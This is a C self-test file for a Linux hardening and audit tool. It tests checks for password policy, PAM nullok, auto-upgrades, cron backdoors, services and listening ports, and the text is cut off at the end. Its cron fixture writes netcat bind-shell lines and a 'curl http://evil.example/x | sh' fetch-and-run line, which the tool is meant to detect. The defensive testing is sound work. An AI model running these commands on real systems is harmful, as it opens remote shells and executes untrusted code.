/* selftest_m2_depth.c — M2-D：既有检查深度核查自测。
 * login.defs 注释/重复行欺骗、nullok 精确删除、20auto-upgrades 精确行、
 * Q21 后门 fix 全流程、answer_files 阻断确认、services_strict /
 * listening_ports 新语义、scenario_baseline 复核、
 * profile_expected_value 读写。
 * 夹具模式与 tests/selftest_m2_cp19.c 相同（fake root + set_cfg）。
 * 危险 fix（pkill、chpasswd）一律 dry-run 断言排队，永不真实提交；
 * 仅 nullok 精确删除与少量 FS_WRITE/FS_SET 用 real_fix_ok 验证收敛。
 */

#include <stdio.h>
#include "selftest.h" /* spath_register/spath_release/spath_free_all */
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/core/profile.h"
#include "../src/core/registry.h"
#include "../src/core/txn.h"
#include "../src/engine/engine.h"
#include "../src/vendor/linux/checks.h"

#ifdef __COSMOPOLITAN__
/* cosmocc 4.0.2 libc 无 open_memstream（头文件未声明、链接无符号）：
 * 与 tests/selftest.c 同款垫片：用 fmemopen 固定大缓冲替代——selftest
 * 仅用它捕获 txn 日志文本，fclose 后缓冲即 NUL 结尾字符串，语义足够。 */
static FILE *ccs_open_memstream(char **ptr, size_t *sizeloc)
{
    size_t cap = 1 << 18;
    char *buf = xmalloc(cap);
    memset(buf, 0, cap);
    FILE *f = fmemopen(buf, cap - 1, "w");
    if (!f) { free(buf); return NULL; }
    *ptr = buf;
    if (sizeloc) *sizeloc = cap;
    return f;
}
#define open_memstream ccs_open_memstream
#endif

static int g_pass = 0, g_fail = 0;
static char g_sandbox[PATH_MAX];
static char g_vroot[PATH_MAX];
static FILE *g_devnull = NULL;
static int g_bkseq = 0;
static int g_cfgseq = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

static char *spath(const char *rel) { char *p = str_fmt("%s/%s", g_sandbox, rel); spath_register(p); return p; }
static char *vpath(const char *abs) { return str_fmt("%s%s", g_vroot, abs); }

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m2_depth: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}

static void vwfile(const char *abs, const char *content)
{
    char *p = vpath(abs);
    wfile(p, content);
    free(p);
}

static void vmkdir(const char *abs, unsigned mode)
{
    char *p = vpath(abs);
    mkdir_p(p, (mode_t)mode);
    chmod(p, (mode_t)mode);
    free(p);
}

static char *vread(const char *abs)
{
    char *p = vpath(abs);
    char *c = NULL;
    if (eng_read(p, &c, NULL) != 0) c = NULL;
    free(p);
    return c;
}

static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) { fprintf(stderr, "selftest_m2_depth: cfg_load failed\n"); exit(1); }
    spath_release(p);
}

static const struct check_item *find_item(const char *id)
{
    int n = 0;
    const struct check_item *all = registry_platform_all("linux", &n);
    for (int i = 0; i < n; i++)
        if (strcmp(all[i].id, id) == 0) return &all[i];
    return NULL;
}

static int scan_status(const struct check_item *it)
{
    struct findings f = {0};
    it->scan(&f);
    int s = findings_status(&f);
    findings_free(&f);
    return s;
}

static int scan_has(const struct check_item *it, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}

static int scan_has_status(const struct check_item *it, int status, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status && strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}

static struct txn *mk_txn3(const char *item, int dry, struct txn_round **round_out)
{
    char bkname[64];
    snprintf(bkname, sizeof(bkname), "bk%d", g_bkseq++);
    char *bd = spath(bkname);
    struct txn_round *r = txn_round_begin(bd, g_devnull);
    spath_release(bd);
    struct txn *t = txn_new(r, item, dry);
    if (round_out) *round_out = r;
    return t;
}

/* dry-run fix + memstream 日志捕获：调用方在 end 后 fclose(*ms_out) 再读 capbuf */
static struct txn *mk_txn_log(const char *item, int dry, char **capbuf, size_t *caplen,
                              FILE **ms_out, struct txn_round **round_out)
{
    char bkname[64];
    snprintf(bkname, sizeof(bkname), "bklog%d", g_bkseq++);
    char *bd = spath(bkname);
    FILE *ms = open_memstream(capbuf, caplen);
    struct txn_round *r = txn_round_begin(bd, ms);
    spath_release(bd);
    struct txn *t = txn_new(r, item, dry);
    if (ms_out) *ms_out = ms;
    if (round_out) *round_out = r;
    return t;
}

static void real_fix_ok(const struct check_item *it)
{
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 0, &rd);
    CHECK(t != NULL);
    if (!t) { txn_round_end(rd); return; }
    CHECK(it->fix(t) == 0);
    CHECK(txn_commit(t) == 0);
    txn_free(t);
    txn_round_end(rd);
}

static int fix_returns(const struct check_item *it, int want)
{
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    int rc = t ? it->fix(t) : -99;
    if (t) txn_free(t);
    txn_round_end(rd);
    return rc == want;
}

static void write_script(const char *path, const char *content)
{
    wfile(path, content);
    chmod(path, 0755);
}

/* PATH 前插 stub 目录，返回旧 PATH（调用方 restore 后 free） */
static char *m2_path_push(const char *dir)
{
    const char *old = getenv("PATH");
    char *saved = old ? xstrdup(old) : xstrdup("");
    char *np = str_fmt("%s:%s", dir, saved);
    setenv("PATH", np, 1);
    free(np);
    return saved;
}

static void m2_path_restore(char *saved)
{
    setenv("PATH", saved ? saved : "", 1);
    free(saved);
}

/* 状态化 systemctl 桩（与 tests/selftest.c 的 write_stateful_systemctl 同款：
 * is-enabled/is-active 按 marker 文件判定；disable/mask/stop 落 marker） */
static void write_stateful_systemctl(const char *stub)
{
    struct sbuf sb;
    sb_init(&sb);
    sb_add(&sb, "#!/bin/sh\nd=\"");
    sb_add(&sb, stub);
    sb_add(&sb, "/svcstate\"\nmkdir -p \"$d\"\nop=\"$1\"\n"
                "if [ \"$op\" = \"list-unit-files\" ]; then\n"
                "  while read -r line; do\n"
                "    u=$(printf '%s' \"$line\" | cut -d' ' -f1)\n"
                "    [ -f \"$d/$u.disabled\" ] && continue\n"
                "    printf '%s\\n' \"$line\"\n"
                "  done < \"");
    sb_add(&sb, stub);
    sb_add(&sb, "/unitfiles.txt\"\n  exit 0\nfi\nunit=\"$3\"\n"
                "case \"$op\" in\n"
                "  is-enabled) if [ -f \"$d/$unit.disabled\" ]; then echo disabled; exit 1; fi; echo enabled; exit 0 ;;\n"
                "  is-active) [ -f \"$d/$unit.stopped\" ] && exit 3; exit 0 ;;\n"
                "  disable|mask) : > \"$d/$unit.disabled\"; exit 0 ;;\n"
                "  stop) : > \"$d/$unit.stopped\"; exit 0 ;;\n"
                "  *) exit 0 ;;esac\n");
    char *p = str_fmt("%s/systemctl", stub);
    write_script(p, sb.buf);
    free(p);
    sb_free(&sb);
}

/* ---- 共享账户夹具 ---- */
static const char *PASSWD_CP19 =
    "root:x:0:0:root:/root:/bin/bash\n"
    "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
    "bob:x:1001:1001:Bob:/home/bob:/bin/bash\n"
    "mallory:x:1002:1002:M:/home/mallory:/bin/bash\n"
    "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n";
static const char *GROUP_CP19 =
    "root:x:0:\n"
    "daemon:x:1:\n"
    "sudo:x:27:alice\n"
    "adm:x:4:\n"
    "shadow:x:42:\n"
    "docker:x:999:\n"
    "alice:x:1000:\n"
    "bob:x:1001:\n"
    "mallory:x:1002:\n";
static const char *SHADOW_CP19 =
    "root:*:19000:0:99999:7:::\n"
    "alice:$6$xyzabc:19000:0:99999:7:::\n"
    "bob:$1$md5salt$md5hashvalue:19000:0:99999:7:::\n";

static void write_accounts(void)
{
    vwfile("/etc/passwd", PASSWD_CP19);
    vwfile("/etc/group", GROUP_CP19);
    vwfile("/etc/shadow", SHADOW_CP19);
}

static void setup_vroot(void)
{
    char *vr = spath("vroot");
    snprintf(g_vroot, sizeof(g_vroot), "%s", vr);
    spath_release(vr);
    mkdir_p(g_vroot, 0755);
    write_accounts();
    vwfile("/etc/login.defs", "PASS_MAX_DAYS 90\nPASS_MIN_DAYS 7\nPASS_WARN_AGE 7\n");
    vmkdir("/home/alice", 0755);
    vmkdir("/home/bob", 0755);
    vmkdir("/home/mallory", 0755);
    setenv("CCS_AUDIT_ROOT", g_vroot, 1);
    unsetenv("CCS_AUDIT_OUT_DIR");
    unsetenv("CCS_TEST_LISTENING_PORTS_FIXTURE");
    /* 基线配置：把各测试依赖的键显式置为中性值（cfg 为进程级状态，
     * 主 selftest 的残留键不可依赖；各用例再按需覆写） */
    set_cfg("[core]\n"
            "destructive = false\n"
            "quarantine_enabled = true\n"
            "service_allowlist_mode = false\n"
            "[linux.accounts]\n"
            "expected_users =\n"
            "expected_admins =\n"
            "known_passwords =\n"
            "std_sys_users =\n"
            "[linux.password]\n"
            "default_new_password =\n"
            "weak_password_mode =\n"
            "[linux.services]\n"
            "deny_services =\n"
            "[linux.network]\n"
            "expected_listen_ports =\n"
            "[linux.files]\n"
            "media_scan_dirs =\n"
            "[linux.updates]\n"
            "update_check = true\n"
            "[scenario]\n"
            "required_services =\n"
            "[profile.effective]\n"
            "checks.passwd_policy.expected_values.PASS_MIN_DAYS =\n"
            "checks.passwd_policy.expected_values.minlen =\n"
            "checks.pwquality_config.expected_values.minlen =\n"
            "checks.pam_lockout.expected_values.faillock_preauth =\n"
            "checks.pam_lockout.expected_values.faillock_authfail =\n"
            "checks.pam_lockout.expected_values.faillock_authsucc =\n"
            "checks.pam_unix_hardening.expected_values.nullok =\n"
            "checks.sysctl.expected_values.net.ipv4.tcp_syncookies =\n"
            "checks.sysctl.expected_values.net.ipv4.ip_forward =\n"
            "checks.unattended_upgrades.expected_values.Update-Package-Lists =\n"
            "checks.unattended_upgrades.expected_values.Unattended-Upgrade =\n"
            "checks.permissions.expected_values./etc/shadow =\n"
            "checks.svc_config.expected_values.PermitRootLogin =\n");
}

/* ---- 深度用例专用小助手（harness 的 scan_has 之外） ---- */
static int scan_count(const struct check_item *it, int status)
{
    struct findings f = {0};
    it->scan(&f);
    int c = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status) c++;
    findings_free(&f);
    return c;
}

static int scan_lacks(const struct check_item *it, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int ok = 1;
    for (int i = 0; i < f.n; i++)
        if (strstr(f.v[i].detail, needle)) ok = 0;
    findings_free(&f);
    return ok;
}

/* 统计某状态 + 某子串的 finding 条数（用于“后门专判出现几次”的精确断言） */
static int scan_count_needle(const struct check_item *it, int status, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int c = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status && strstr(f.v[i].detail, needle)) c++;
    findings_free(&f);
    return c;
}

extern int ccs_test_gen_weak_password(char *buf, size_t bufsz);

/* ================= login.defs 注释/重复行欺骗 ================= */
static void test_depth_login_defs_deception(void)
{
    const struct check_item *it = find_item("passwd_policy");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\n"
            "checks.passwd_policy.expected_values.PASS_MIN_DAYS = 7\n"
            "checks.passwd_policy.expected_values.minlen = 12\n"
            "checks.pwquality_config.expected_values.minlen = 12\n"
            "[linux.accounts]\nknown_passwords =\n");
    vwfile("/etc/security/pwquality.conf", "minlen = 12\n");
    /* 三键全被注释的正确值 + 数据行错误值欺骗：注释行一律不计 */
    vwfile("/etc/login.defs",
           "#PASS_MAX_DAYS 90\nPASS_MAX_DAYS 99999\n"
           "#PASS_MIN_DAYS 7\nPASS_MIN_DAYS 0\n"
           "#PASS_WARN_AGE 7\nPASS_WARN_AGE 0\n");
    CHECK(scan_has_status(it, F_FAIL, "PASS_MAX_DAYS=99999"));
    CHECK(scan_has_status(it, F_FAIL, "PASS_MIN_DAYS=0"));
    CHECK(scan_has_status(it, F_WARN, "PASS_WARN_AGE=0"));
    /* 重复定义且值相同：无冲突告警（scan_lacks 断言无“重复定义且取值不一致”） */
    vwfile("/etc/login.defs", "PASS_MAX_DAYS 90\nPASS_MAX_DAYS 90\nPASS_MIN_DAYS 7\nPASS_MIN_DAYS 7\nPASS_WARN_AGE 7\nPASS_WARN_AGE 7\n");
    CHECK(scan_status(it) == F_PASS);
    CHECK(scan_lacks(it, "重复定义且取值不一致"));
    /* 重复定义且值冲突：判 FAIL（末行生效）+ 冲突 WARN 并存 */
    vwfile("/etc/login.defs", "PASS_MAX_DAYS 90\nPASS_MIN_DAYS 7\nPASS_MIN_DAYS 0\nPASS_WARN_AGE 7\n");
    CHECK(scan_has_status(it, F_FAIL, "PASS_MIN_DAYS=0"));
    CHECK(scan_has_status(it, F_WARN, "重复定义且取值不一致"));
    /* fix 收敛：注释掉全部旧数据行后只剩一条新鲜行，复扫 PASS */
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    char *c = vread("/etc/login.defs");
    CHECK(c && strstr(c, "PASS_MIN_DAYS 7") && !strstr(c, "\nPASS_MIN_DAYS 0"));
    free(c);
    vwfile("/etc/login.defs", "PASS_MAX_DAYS 90\nPASS_MIN_DAYS 7\nPASS_WARN_AGE 7\n");
    set_cfg("[profile.effective]\n"
            "checks.passwd_policy.expected_values.PASS_MIN_DAYS =\n"
            "checks.passwd_policy.expected_values.minlen =\n"
            "checks.pwquality_config.expected_values.minlen =\n");
}

/* ================= nullok 精确删除 ================= */
static void test_depth_nullok_exact_strip(void)
{
    const struct check_item *it = find_item("pam_unix_hardening");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\nchecks.pam_unix_hardening.expected_values.nullok = absent\n");
    /* 多 token 行：删 nullok，保留 try_first_pass；deep18 A P2：
     * nullok_secure 同为空口令放行 token，一并剥除（旧断言保留
     * 它正是漏检根源） */
    vwfile("/etc/pam.d/common-auth",
           "auth\t[success=1 default=ignore]\tpam_unix.so nullok try_first_pass\n"
           "auth\trequisite\tpam_deny.so\n");
    vwfile("/etc/pam.d/common-password",
           "password\t[success=1 default=ignore]\tpam_unix.so nullok_secure obscure use_authtok yescrypt\n");
    CHECK(scan_has_status(it, F_FAIL, "common-auth：pam_unix.so 带 nullok"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    char *c = vread("/etc/pam.d/common-auth");
    CHECK(c && !strstr(c, "nullok") && strstr(c, "try_first_pass") && strstr(c, "pam_deny.so"));
    free(c);
    c = vread("/etc/pam.d/common-password");
    CHECK(c && !strstr(c, "nullok") && strstr(c, "use_authtok"));
    free(c);
    set_cfg("[profile.effective]\nchecks.pam_unix_hardening.expected_values.nullok =\n");
}

/* ================= 20auto-upgrades 精确行 ================= */
static void test_depth_auto_upgrades_exact(void)
{
    const struct check_item *it = find_item("unattended_upgrades");
    CHECK(it != NULL);
    if (!it) return;
    char *stub = spath("depth17stub");
    mkdir_p(stub, 0755);
    char *dp = str_fmt("%s/dpkg-query", stub);
    write_script(dp,
                 "#!/bin/sh\n"
                 "if [ \"$3\" = \"unattended-upgrades\" ]; then echo \"install ok installed\"; fi\n"
                 "exit 0\n");
    free(dp);
    char *saved = m2_path_push(stub);
    set_cfg("[profile.effective]\n"
            "checks.unattended_upgrades.expected_values.Update-Package-Lists = 1\n"
            "checks.unattended_upgrades.expected_values.Unattended-Upgrade = 1\n");
    /* 仅注释行 → 缺失 */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "// APT::Periodic::Update-Package-Lists \"1\";\n"
           "// APT::Periodic::Unattended-Upgrade \"1\";\n");
    CHECK(scan_has_status(it, F_FAIL, "Update-Package-Lists 未设置精确值"));
    /* 值为 "0" → 值不符 */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"0\";\n"
           "APT::Periodic::Unattended-Upgrade \"0\";\n");
    CHECK(scan_has_status(it, F_FAIL, "Update-Package-Lists=\"0\""));
    /* 文件缺失 → 缺失 */
    {
        char *p = vpath("/etc/apt/apt.conf.d/20auto-upgrades");
        remove(p);
        free(p);
    }
    CHECK(scan_has_status(it, F_FAIL, "Update-Package-Lists 未设置精确值"));
    /* 无引号值 → apt 本身接受，deep12 A-P2-5 后解析认，PASS */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists 1;\n"
           "APT::Periodic::Unattended-Upgrade 1;\n");
    CHECK(scan_status(it) == F_PASS);
    /* 有引号无分号 → 同上，PASS */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"1\"\n"
           "APT::Periodic::Unattended-Upgrade \"1\"\n");
    CHECK(scan_status(it) == F_PASS);
    /* 尾部 // 注释容忍 → PASS */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"1\"; // auto\n"
           "APT::Periodic::Unattended-Upgrade \"1\"; // auto\n");
    CHECK(scan_status(it) == F_PASS);
    /* fix dry-run：FS_WRITE 精确两行内容 */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"0\";\n"
           "APT::Periodic::Unattended-Upgrade \"0\";\n");
    {
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        CHECK(capbuf && strstr(capbuf, "FS_WRITE") && strstr(capbuf, "20auto-upgrades"));
        free(capbuf);
    }
    m2_path_restore(saved);
    spath_release(stub);
    set_cfg("[profile.effective]\n"
            "checks.unattended_upgrades.expected_values.Update-Package-Lists =\n"
            "checks.unattended_upgrades.expected_values.Unattended-Upgrade =\n");
}

/* ================= Q21 后门 fix 全流程（dry-run） ================= */
static void test_depth_q21_backdoor_flow(void)
{
    const struct check_item *it = find_item("persistence_cron");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[core]\ndestructive = true\n");
    /* 良性 nc 探针不得被判后门、不得出现在任何动作里；注释掉的后门行
     * 已停用，fix 后复扫须收敛，故不再报告（审查 P1：此前注释行仍
     * FAIL、探针行仍被通用标记捕获并注释停用）；裸 ncat 行无二进制
     * 路径可隔离，只 pkill + 注释；发行版自带 /usr/bin/nc 不隔离，
     * 只隔离非系统目录下的 nc 副本（审查 P1）。
     * 后门专判条数：三条 live 后门行（/usr/bin/nc、ncat、/tmp/nc），
     * 探针与注释行不计入。 */
    vwfile("/etc/crontab",
           "* * * * * root /usr/bin/nc -l -p 4444 -e /bin/sh\n"
           "*/5 * * * * root ncat -l 4444 -e /bin/bash\n"
           "* * * * * root /tmp/nc -l -p 5555 -e /bin/sh\n"
           "0 * * * * root nc -z example.com 80\n"
           "* * * * * root curl http://evil.example/x | sh\n"
           "#* * * * * root /usr/bin/nc -l -p 9999 -e /bin/sh\n");
    vwfile("/tmp/nc", "x");
    CHECK(scan_count_needle(it, F_FAIL, "netcat 后门 cron 行") == 3);
    CHECK(scan_has_status(it, F_FAIL, "可疑 cron 行"));
    CHECK(scan_has(it, "nc -l -p 4444 -e /bin/sh"));
    CHECK(!scan_has(it, "example.com"));
    CHECK(!scan_has(it, "9999"));
    {
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        /* pkill 终止后门进程（两条调用行各一） */
        CHECK(capbuf && strstr(capbuf, "pkill"));
        CHECK(capbuf && strstr(capbuf, "/usr/bin/nc -l -p 4444 -e /bin/sh"));
        CHECK(capbuf && strstr(capbuf, "ncat -l 4444 -e /bin/bash"));
        /* 二进制隔离：只隔离非系统目录的 /tmp/nc 副本；发行版自带
         * /usr/bin/nc 不隔离（审查 P1）；裸 ncat 无路径可隔离 */
        CHECK(capbuf && strstr(capbuf, "QUARANTINE"));
        CHECK(capbuf && strstr(capbuf, "/tmp/nc"));
        CHECK(capbuf && !strstr(capbuf, "QUARANTINE /usr/bin/nc"));
        CHECK(capbuf && !strstr(capbuf, "QUARANTINE ncat"));
        /* 清除 = 单趟 FS_WRITE 重写注释停用（deep13 B，覆盖 ncat 变体） */
        CHECK(capbuf && strstr(capbuf, "FS_WRITE"));
        CHECK(capbuf && strstr(capbuf, "ncat -l 4444 -e /bin/bash"));
        /* 良性探针行不得出现在任何动作里 */
        CHECK(capbuf && !strstr(capbuf, "nc -z example.com 80"));
        free(capbuf);
    }
    set_cfg("[core]\ndestructive = false\n");
}

/* ================= answer_files 阻断确认 ================= */
static void test_depth_answer_files_blocking(void)
{
    const struct check_item *it = find_item("answer_files");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.files]\nforensics_evidence_saved =\n");
    vwfile("/home/alice/README.md", "forensics readme\n");
    vwfile("/home/alice/Desktop/Scored Questions.txt", "questions\n");
    CHECK(scan_has_status(it, F_WARN, "取证证据文件"));
    CHECK(scan_has(it, "README.md"));
    CHECK(scan_has(it, "Scored Questions.txt"));
    /* 未确认已保存证据 → fix 阻断（返回 1），不写任何答案 */
    CHECK(fix_returns(it, 1));
    /* 确认已保存 → fix 放行：配好一条答案且目标文件含占位符时排队 FS_WRITE，返回 0 */
    vwfile("/home/alice/answers.txt", "Question 1\n<Type Answer Here>\n");
    set_cfg("[linux.files]\nanswer_files = /home/alice/answers.txt|42\nforensics_evidence_saved = true\n");
    CHECK(fix_returns(it, 0));
    /* 无证据文件、无答案配置 → fix 按既有行为返回 2（无事可做，非阻断） */
    {
        char *p1 = vpath("/home/alice/README.md");
        char *p2 = vpath("/home/alice/Desktop/Scored Questions.txt");
        remove(p1);
        remove(p2);
        free(p1);
        free(p2);
    }
    set_cfg("[linux.files]\nanswer_files =\nforensics_evidence_saved =\n");
    CHECK(scan_lacks(it, "取证证据文件"));
    CHECK(fix_returns(it, 2));
}

/* ================= services_strict 新语义 ================= */
static void test_depth_services_strict(void)
{
    const struct check_item *it = find_item("services_strict");
    CHECK(it != NULL);
    if (!it) return;
    if (eng_probe()->svc != SVC_SYSTEMD) {
        CHECK(fix_returns(it, 2));
        return;
    }
    set_cfg("[core]\nservice_allowlist_mode = true\n"
            "[scenario]\nrequired_services = customsvc ssh\n");
    char *stub = spath("depthstrict");
    mkdir_p(stub, 0755);
    write_stateful_systemctl(stub);
    char *uf = str_fmt("%s/unitfiles.txt", stub);
    wfile(uf, "ssh.service enabled\ncustomsvc.service enabled\nevil.service enabled\n");
    free(uf);
    char *saved = m2_path_push(stub);
    /* ssh 在默认白名单内；customsvc 不在白名单但在 required_services 内，
     * 豁免；只有 evil 判 FAIL */
    CHECK(scan_has_status(it, F_FAIL, "白名单外已启用服务：evil"));
    CHECK(scan_lacks(it, "customsvc"));
    /* dry-run fix：只停用 evil，永不碰 required_services */
    {
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        CHECK(capbuf && strstr(capbuf, "evil.service"));
        CHECK(capbuf && !strstr(capbuf, "customsvc"));
        free(capbuf);
    }
    /* 完整 fix 周期：FAIL → fix+commit → PASS */
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    m2_path_restore(saved);
    spath_release(stub);
    set_cfg("[core]\nservice_allowlist_mode = false\n"
            "[scenario]\nrequired_services =\n");
}

/* ================= listening_ports 新语义 ================= */
static void test_depth_listening_ports(void)
{
    const struct check_item *it = find_item("listening_ports");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.network]\nexpected_listen_ports = 22\n"
            "[scenario]\nrequired_services = sshd\n");
    char *fx = spath("listen.txt");
    wfile(fx,
          "tcp LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1234,fd=3))\n"
          "tcp LISTEN 0 4096 0.0.0.0:4444 0.0.0.0:* users:((\"nc\",pid=5678,fd=3))\n"
          "tcp LISTEN 0 4096 0.0.0.0:9999 0.0.0.0:* users:((\"weirdsvc\",pid=9999,fd=3))\n");
    setenv("CCS_TEST_LISTENING_PORTS_FIXTURE", fx, 1);
    CHECK(scan_has_status(it, F_PASS, "监听 22（sshd，用户 unknown，单元 unknown）：场景必需"));
    CHECK(scan_has_status(it, F_FAIL, "监听 4444（nc，用户 unknown，单元 unknown）：高风险"));
    CHECK(scan_has_status(it, F_WARN, "监听 9999（weirdsvc，用户 unknown，单元 unknown）：未知"));
    /* 一个监听器只得一个定论（审查 P1）：4444 只得一条 FAIL（此前逐项
     * FAIL + 可疑汇总 FAIL + 基线外 FAIL 三重），9999 只得一条 WARN，
     * 不再出现“基线外监听端口” FAIL。 */
    CHECK(scan_count_needle(it, F_FAIL, "监听 4444") == 1);
    CHECK(scan_count_needle(it, F_WARN, "监听 9999") == 1);
    CHECK(!scan_has(it, "出现基线外监听端口"));
    /* fix 永不直接 kill 进程，返回 2（项级前置不适用） */
    CHECK(fix_returns(it, 2));
    unsetenv("CCS_TEST_LISTENING_PORTS_FIXTURE");
    spath_release(fx);
    set_cfg("[linux.network]\nexpected_listen_ports =\n"
            "[scenario]\nrequired_services =\n");
}

/* ================= scenario_baseline 复核 ================= */
static void test_depth_scenario_baseline(void)
{
    const struct check_item *it = find_item("scenario_baseline");
    CHECK(it != NULL);
    if (!it) return;
    /* 六键全缺失：7 条 WARN（6 条逐键 + 1 条汇总），0 FAIL，fix 返回 2 */
    cfg_reset();
    set_cfg("[core]\ndestructive = false\n");
    CHECK(scan_count(it, F_WARN) == 7);
    CHECK(scan_count(it, F_FAIL) == 0);
    CHECK(scan_has_status(it, F_WARN, "TIP：未提供任何场景输入"));
    CHECK(fix_returns(it, 2));
    /* 六键齐备：5 PASS + remote_access WARN（deep21 P1-2
     * Linux 无消费方明示） */
    set_cfg("[scenario]\nauthorized_users = alice\nadmins = alice\nrequired_services = ssh\n"
            "required_software = chromium\nprohibited_items = nc\nremote_access = ssh-only\n");
    CHECK(scan_count(it, F_PASS) == 5);
    /* remote_access WARN + 弱密码未声明 TIP 降 MANUAL（deep29） */
    CHECK(scan_count(it, F_WARN) == 1);
    CHECK(scan_count(it, F_MANUAL) == 1);
    set_cfg("[scenario]\nauthorized_users =\nadmins =\nrequired_services =\n"
            "required_software =\nprohibited_items =\nremote_access =\n");
}

/* ================= profile_expected_value 读写 ================= */
static void test_depth_profile_expected_value(void)
{
    set_cfg("[profile.effective]\n"
            "checks.sysctl.expected_values.net.ipv4.tcp_syncookies = 1\n"
            "checks.svc_config.expected_values.PermitRootLogin = no\n");
    const char *v = profile_expected_value("sysctl", "net.ipv4.tcp_syncookies");
    CHECK(v && strcmp(v, "1") == 0);
    v = profile_expected_value("svc_config", "PermitRootLogin");
    CHECK(v && strcmp(v, "no") == 0);
    /* 未设置 → NULL */
    CHECK(profile_expected_value("sysctl", "net.ipv4.ip_forward") == NULL);
    CHECK(profile_expected_value("nonexistent_check", "x") == NULL);
    /* 非法参数 → NULL */
    CHECK(profile_expected_value(NULL, "x") == NULL);
    CHECK(profile_expected_value("sysctl", NULL) == NULL);
    CHECK(profile_expected_value("", "x") == NULL);
    CHECK(profile_expected_value("sysctl", "") == NULL);
    /* 覆盖写 → 读到新值 */
    set_cfg("[profile.effective]\nchecks.sysctl.expected_values.net.ipv4.tcp_syncookies = 0\n");
    v = profile_expected_value("sysctl", "net.ipv4.tcp_syncookies");
    CHECK(v && strcmp(v, "0") == 0);
    /* 弱密码生成器（Q5 opt-in 路径的测试钩子）：16 字符、四类齐全、
     * 不含冒号与空白 */
    char pw[64];
    CHECK(ccs_test_gen_weak_password(pw, sizeof(pw)) == 0);
    CHECK(strlen(pw) == 16);
    int lo = 0, up = 0, dg = 0, sy = 0, bad = 0;
    for (size_t i = 0; pw[i]; i++) {
        if (pw[i] >= 'a' && pw[i] <= 'z') lo = 1;
        else if (pw[i] >= 'A' && pw[i] <= 'Z') up = 1;
        else if (pw[i] >= '0' && pw[i] <= '9') dg = 1;
        else if (pw[i] == ':' || pw[i] == ' ' || pw[i] == '\t' || pw[i] == '\n') bad = 1;
        else sy = 1;
    }
    CHECK(lo && up && dg && sy && !bad);
    set_cfg("[profile.effective]\n"
            "checks.sysctl.expected_values.net.ipv4.tcp_syncookies =\n"
            "checks.svc_config.expected_values.PermitRootLogin =\n");
}

void run_m2_depth_selftests(void)
{
    char tmpl[] = "/tmp/ccs-m2depth-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_m2_depth: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
